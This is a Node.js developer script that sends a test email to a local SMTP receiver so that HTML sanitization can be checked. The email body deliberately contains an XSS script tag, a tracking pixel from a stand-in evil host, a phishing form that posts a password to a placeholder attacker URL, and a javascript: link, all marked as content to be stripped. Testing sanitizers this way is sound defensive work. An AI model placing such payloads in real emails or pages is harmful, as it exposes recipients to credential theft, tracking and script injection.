/**
 * Dev utility: deliver a test email to the local SMTP receiver.
 *
 * Usage:
 *   node server/scripts/send-test-email.js <address> [subject]
 *
 * The HTML body intentionally includes a <script>, a remote tracking pixel,
 * a form, and a javascript: link so you can confirm sanitization strips them
 * while keeping the safe content and the verification link.
 */
import nodemailer from 'nodemailer';

const [address, subject = 'Welcome! Verify your account'] = process.argv.slice(2);
if (!address) {
  console.error('Usage: node send-test-email.js <recipient-address> [subject]');
  process.exit(1);
}

const transport = nodemailer.createTransport({
  host: '127.0.0.1',
  port: Number(process.env.SMTP_PORT || 2525),
  secure: false,
  tls: { rejectUnauthorized: false },
});

const html = `
  <div style="font-family: Arial, sans-serif; max-width: 480px; margin: 0 auto;">
    <h2 style="color: #4f46e5;">Confirm your email address</h2>
    <p>Hi there! Click the button below to verify your account.</p>
    <p style="text-align: center;">
      <a href="https://example.com/verify?code=ABC123"
         style="background-color: #4f46e5; color: #ffffff; padding: 12px 24px; text-decoration: none; border-radius: 8px;">
        Verify Email
      </a>
    </p>
    <p style="color: #6b7280; font-size: 12px;">Your verification code is <strong>ABC123</strong>.</p>
    <!-- everything below here must be stripped by the sanitizer -->
    <script>alert('xss')</script>
    <img src="https://tracker.evil.example/pixel.gif" width="1" height="1" alt="">
    <form action="https://phish.example/steal"><input name="password"><button>Login</button></form>
    <a href="javascript:alert(1)">dangerous link</a>
  </div>
`;

const info = await transport.sendMail({
  from: '"Example App" <noreply@example.com>',
  to: address,
  subject,
  text: `Hi there! Verify your account: https://example.com/verify?code=ABC123 (code: ABC123)`,
  html,
});

console.log('Delivered:', info.response);
